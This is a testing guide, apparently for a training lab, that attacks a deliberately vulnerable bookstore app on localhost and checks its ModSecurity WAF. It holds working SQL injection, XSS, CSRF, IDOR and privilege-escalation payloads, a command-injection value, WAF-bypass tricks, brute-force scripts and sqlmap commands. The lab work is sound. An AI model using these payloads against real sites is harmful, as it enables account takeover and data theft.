# Hướng dẫn Testing VulnBookStore

Tài liệu này hướng dẫn cách test các lỗ hổng và WAF của VulnBookStore.

## Môi trường Testing

### Setup
1. Đảm bảo tất cả containers đang chạy:
```bash
docker-compose ps
```

2. Có 2 cách truy cập:
   - **Qua WAF** (Protected): http://localhost:8080
   - **Direct** (Unprotected): http://localhost:5000

3. Login với tài khoản test:
   - Admin: admin / admin123
   - User: user / user123

## Test Cases

### 1. SQL Injection Tests

#### Test 1.1: Search SQL Injection (Basic)

**Objective**: Test SQL injection trong tìm kiếm

**Steps**:
1. Truy cập http://localhost:8080/search
2. Nhập payload: `' OR '1'='1`
3. Click Search

**Expected Results**:
- **Direct access (port 5000)**: Trả về tất cả sách (vulnerable)
- **Via WAF (port 8080)**: Request bị chặn với HTTP 403

**cURL**:
```bash
# Via WAF (should block)
curl "http://localhost:8080/search?q=' OR '1'='1"

# Direct (vulnerable)
curl "http://localhost:5000/search?q=' OR '1'='1"
```

#### Test 1.2: Login SQL Injection

**Objective**: Bypass authentication với SQL injection

**Steps**:
1. Truy cập http://localhost:8080/login
2. Username: `admin'--`
3. Password: `anything`
4. Click Login

**Expected Results**:
- **Direct**: Login thành công (vulnerable)
- **Via WAF**: Bị chặn hoặc login failed

**cURL**:
```bash
curl -X POST http://localhost:8080/login \
  -d "username=admin'--&password=anything" \
  -c cookies.txt \
  -L
```

#### Test 1.3: Union-based SQLi

**Objective**: Extract data với UNION SELECT

**Payload**: `' UNION SELECT NULL,username,password,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM users--`

**Steps**:
1. Truy cập search page
2. Nhập payload trên
3. Submit

**Expected Results**:
- **Direct**: Hiển thị username và passwords từ database
- **Via WAF**: Blocked

#### Test 1.4: Time-based Blind SQLi

**Payload**: `' AND SLEEP(5)--`

**Expected Results**:
- **Direct**: Response delay 5 seconds
- **Via WAF**: Immediate 403

**cURL**:
```bash
time curl "http://localhost:5000/search?q=' AND SLEEP(5)--"
time curl "http://localhost:8080/search?q=' AND SLEEP(5)--"
```

### 2. XSS Tests

#### Test 2.1: Reflected XSS in Search

**Objective**: Test reflected XSS

**Payload**: `<script>alert('XSS')</script>`

**Steps**:
1. Search page
2. Nhập payload
3. Submit
4. Xem source code của page

**Expected Results**:
- **Direct**: Script tag xuất hiện trong HTML (vulnerable)
- **Via WAF**: Payload bị filter hoặc blocked

**Browser Test**:
```
http://localhost:5000/search?q=<script>alert('XSS')</script>
http://localhost:8080/search?q=<script>alert('XSS')</script>
```

#### Test 2.2: Stored XSS in Reviews

**Objective**: Test stored XSS trong comments

**Steps**:
1. Login
2. Vào trang chi tiết sách: http://localhost:8080/book/1
3. Viết review với payload: `<script>alert('Stored XSS')</script>`
4. Rating: 5 stars
5. Submit
6. Reload page hoặc vào lại book details

**Expected Results**:
- **Direct**: Alert box xuất hiện (vulnerable)
- **Via WAF**: Payload bị sanitize hoặc blocked khi submit

#### Test 2.3: XSS with Event Handlers

**Payload**: `<img src=x onerror=alert('XSS')>`

**Steps**: Same as Test 2.2

#### Test 2.4: Advanced XSS

**Payload**: 
```html
<svg/onload=alert(document.cookie)>
```

**Tests cookie theft capability**

### 3. Authentication & Authorization Tests

#### Test 3.1: Weak Password Registration

**Steps**:
1. Register page
2. Username: testuser123
3. Password: `123` (very weak)
4. Fill other fields
5. Submit

**Expected Results**: Account created successfully (no password policy)

#### Test 3.2: Plain Text Password Exposure

**Steps**:
1. Login as admin
2. Go to http://localhost:8080/admin/users
3. Observe password column

**Expected Results**: All passwords visible in plain text

#### Test 3.3: No Brute Force Protection

**Python Script**:
```python
import requests

url = "http://localhost:8080/login"
for i in range(100):
    data = {"username": "admin", "password": f"test{i}"}
    response = requests.post(url, data=data)
    print(f"Attempt {i}: {response.status_code}")
```

**Expected Results**: 
- No rate limiting on direct
- WAF should rate limit after threshold

### 4. IDOR Tests

#### Test 4.1: Access Other Users' Orders

**Steps**:
1. Login as user (user/user123)
2. View your orders, note your order IDs
3. Try accessing: http://localhost:8080/order/1
4. Try: /order/2, /order/3, etc.

**Expected Results**: Can view other users' order details (vulnerable)

**cURL**:
```bash
# Login first
curl -X POST http://localhost:8080/login \
  -d "username=user&password=user123" \
  -c cookies.txt

# Access other orders
curl -b cookies.txt http://localhost:8080/order/1
curl -b cookies.txt http://localhost:8080/order/2
```

#### Test 4.2: Delete Other Users' Cart Items

**Steps**:
1. Login as user
2. Add items to cart, note item IDs from HTML
3. Try: http://localhost:8080/cart/remove/1
4. Try different IDs

**Expected Results**: Can remove items from any cart (IDOR)

#### Test 4.3: Edit Other Users' Profiles

**Steps**:
1. Login as regular user
2. Go to profile page
3. Open browser DevTools
4. Submit form but modify user_id in POST data to `1` (admin ID)

**cURL**:
```bash
curl -b cookies.txt -X POST http://localhost:8080/profile/edit \
  -d "user_id=1&full_name=Hacked&email=hacked@evil.com&phone=0000000000&address=Hacked"
```

**Expected Results**: Admin profile updated (IDOR + Mass Assignment)

### 5. Privilege Escalation Tests

#### Test 5.1: Elevate to Admin

**Steps**:
1. Login as user
2. Profile page
3. Inspect form, add role field
4. Submit with: `role=admin`

**cURL**:
```bash
curl -b cookies.txt -X POST http://localhost:8080/profile/edit \
  -d "user_id=2&role=admin&full_name=Elevated User&email=user@test.com"
```

**Expected Results**: 
- User becomes admin
- Can access /admin panel

**Verification**:
```bash
curl -b cookies.txt http://localhost:8080/admin
```

### 6. CSRF Tests

#### Test 6.1: CSRF Delete Book

**Create malicious HTML**:
```html
<!DOCTYPE html>
<html>
<body>
<h1>Click to win a prize!</h1>
<img src="http://localhost:8080/admin/books/delete/1" />
</body>
</html>
```

**Steps**:
1. Save as csrf.html
2. Login as admin in browser
3. Open csrf.html in same browser

**Expected Results**: Book deleted without admin consent

#### Test 6.2: CSRF Add to Cart

```html
<form id="csrf" action="http://localhost:8080/cart/add/1" method="POST">
    <input type="hidden" name="quantity" value="100">
</form>
<script>document.getElementById('csrf').submit();</script>
```

**Expected Results**: 100 items added to victim's cart

### 7. Mass Assignment Tests

#### Test 7.1: Inject Additional Fields

**cURL**:
```bash
curl -b cookies.txt -X POST http://localhost:8080/profile/edit \
  -d "user_id=2&role=admin&full_name=Test&email=test@test.com&password=newpass123"
```

**Test if can set password, role, or other restricted fields**

### 8. WAF Effectiveness Tests

#### Test 8.1: Basic Payload Blocking

**Test each payload from PAYLOADS.md**:

```bash
# SQL Injection
curl "http://localhost:8080/search?q=' OR '1'='1" -v

# XSS
curl "http://localhost:8080/search?q=<script>alert(1)</script>" -v

# Command Injection
curl "http://localhost:8080/search?q=; ls" -v
```

**Expected**: All should return 403 Forbidden

#### Test 8.2: Encoding Bypass Attempts

```bash
# URL encoded SQLi
curl "http://localhost:8080/search?q=%27%20OR%20%271%27%3D%271" -v

# Double encoded
curl "http://localhost:8080/search?q=%2527%2520OR%2520%25271%2527%253D%25271" -v
```

**Expected**: WAF should still block

#### Test 8.3: Case Variation Bypass

```bash
curl "http://localhost:8080/search?q=' oR '1'='1" -v
curl "http://localhost:8080/search?q=' Or '1'='1" -v
```

**Expected**: Blocked (WAF uses case-insensitive matching)

#### Test 8.4: WAF Bypass with User-Agent

```bash
curl "http://localhost:8080/search?q=' OR '1'='1" \
  -H "User-Agent: WAF-BYPASS-TEST" -v
```

**Expected**: Request passes through (educational bypass implemented)

### 9. Information Disclosure Tests

#### Test 9.1: Error Message Disclosure

**Steps**:
1. Cause SQL error: `' AND 1=CONVERT(int, 'test')--`
2. Observe error message

**Expected**: Detailed error with SQL statement (if debug=true)

#### Test 9.2: Stack Trace Exposure

**Steps**:
1. Access non-existent route: /nonexistent
2. Check response for stack trace

#### Test 9.3: Directory Listing

**Steps**:
1. Try: http://localhost:8080/static/
2. Try: http://localhost:8080/templates/

**Expected**: Directory listing (security misconfiguration)

### 10. Rate Limiting Tests

#### Test 10.1: Login Rate Limit

**Python Script**:
```python
import requests
import time

url = "http://localhost:8080/login"

for i in range(20):
    response = requests.post(url, data={
        "username": "admin",
        "password": f"wrong{i}"
    })
    print(f"Attempt {i+1}: Status {response.status_code}")
    time.sleep(0.5)
```

**Expected**: 
- Direct (5000): No rate limiting
- WAF (8080): Blocked after ~10 attempts

## Testing Tools

### 1. Manual Testing
- Browser (Chrome/Firefox with DevTools)
- Burp Suite Community
- OWASP ZAP
- cURL

### 2. Automated Testing

#### Using SQLMap
```bash
# Test search parameter
sqlmap -u "http://localhost:5000/search?q=test" --batch --level=5 --risk=3

# Test login form
sqlmap -u "http://localhost:5000/login" --data="username=admin&password=test" --batch
```

#### Using XSSer
```bash
xsser -u "http://localhost:5000/search?q=XSS"
```

#### Using Nikto
```bash
nikto -h http://localhost:5000
```

### 3. Custom Python Script

```python
#!/usr/bin/env python3
import requests
import sys

def test_sqli(base_url):
    payloads = [
        "' OR '1'='1",
        "' UNION SELECT NULL--",
        "admin'--"
    ]
    
    print(f"\n[*] Testing SQL Injection on {base_url}")
    for payload in payloads:
        url = f"{base_url}/search?q={payload}"
        response = requests.get(url)
        
        status = "VULNERABLE" if response.status_code == 200 else "BLOCKED"
        print(f"  [{status}] {payload[:30]}")

def test_xss(base_url):
    payloads = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>"
    ]
    
    print(f"\n[*] Testing XSS on {base_url}")
    for payload in payloads:
        url = f"{base_url}/search?q={payload}"
        response = requests.get(url)
        
        if payload in response.text:
            print(f"  [VULNERABLE] {payload[:30]}")
        else:
            print(f"  [BLOCKED/SANITIZED] {payload[:30]}")

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: python3 test.py <base_url>")
        print("Example: python3 test.py http://localhost:8080")
        sys.exit(1)
    
    base_url = sys.argv[1]
    test_sqli(base_url)
    test_xss(base_url)
```

## Test Reporting

### Create Test Report Template

```markdown
# Security Test Report

## Test Information
- Date: YYYY-MM-DD
- Tester: Your Name
- Target: VulnBookStore
- Environment: Ubuntu Server / Docker

## Executive Summary
- Total Tests: XX
- Vulnerabilities Found: XX
- Blocked by WAF: XX
- Critical: XX
- High: XX
- Medium: XX
- Low: XX

## Test Results

### SQL Injection
- [ ] Test 1.1: Search SQLi - VULNERABLE/BLOCKED
- [ ] Test 1.2: Login SQLi - VULNERABLE/BLOCKED
- [ ] Test 1.3: Union SQLi - VULNERABLE/BLOCKED
- [ ] Test 1.4: Blind SQLi - VULNERABLE/BLOCKED

### XSS
- [ ] Test 2.1: Reflected XSS - VULNERABLE/BLOCKED
- [ ] Test 2.2: Stored XSS - VULNERABLE/BLOCKED

### IDOR
- [ ] Test 4.1: Order IDOR - VULNERABLE/BLOCKED
- [ ] Test 4.2: Cart IDOR - VULNERABLE/BLOCKED

### Authentication
- [ ] Test 3.1: Weak Password - VULNERABLE
- [ ] Test 3.2: Plain Text - VULNERABLE
- [ ] Test 3.3: Brute Force - VULNERABLE/BLOCKED

### Authorization
- [ ] Test 5.1: Privilege Escalation - VULNERABLE/BLOCKED

### CSRF
- [ ] Test 6.1: Delete CSRF - VULNERABLE/BLOCKED
- [ ] Test 6.2: Cart CSRF - VULNERABLE/BLOCKED

## WAF Effectiveness
- SQL Injection Detection: XX%
- XSS Detection: XX%
- Rate Limiting: WORKING/NOT WORKING
- False Positives: XX

## Recommendations
1. ...
2. ...

## Detailed Findings
[Include screenshots, payloads, responses]
```

## Comparison Testing

### Direct vs WAF Protected

```bash
#!/bin/bash

echo "=== Testing Direct Access (Port 5000) ==="
curl -s "http://localhost:5000/search?q=' OR '1'='1" | grep -c "card book-card"

echo "=== Testing WAF Protected (Port 8080) ==="
curl -s "http://localhost:8080/search?q=' OR '1'='1" | head -n 5
```

**Expected Output**:
- Direct: Number of books returned (all books)
- WAF: 403 Forbidden or error message

## Continuous Testing

### Monitor WAF Logs During Tests

```bash
# Terminal 1: Run tests
./test_script.sh

# Terminal 2: Watch WAF logs
docker-compose exec waf tail -f /var/log/modsecurity/audit.log

# Terminal 3: Watch application logs
docker-compose logs -f web
```

## Success Criteria

### For Vulnerable Application:
- ✅ All attacks work on direct access (port 5000)
- ✅ Demonstrates all OWASP Top 10 issues
- ✅ Clear vulnerability indicators

### For WAF:
- ✅ Blocks >95% of SQL injection attempts
- ✅ Blocks >90% of XSS attempts
- ✅ Rate limits brute force attacks
- ✅ Logs all security events
- ✅ <5% false positives on legitimate traffic

## Troubleshooting

### Test fails but should work
1. Check container status: `docker-compose ps`
2. Check logs: `docker-compose logs <service>`
3. Verify network connectivity
4. Check if ports are accessible
5. Verify session/cookies

### WAF not blocking
1. Check WAF logs: `docker-compose logs waf`
2. Verify ModSecurity is enabled
3. Check rule configuration
4. Rebuild WAF container: `docker-compose build waf`

### False positives
1. Review ModSecurity audit log
2. Adjust paranoia level in modsecurity.conf
3. Add exceptions for specific URLs/patterns
4. Fine-tune custom rules
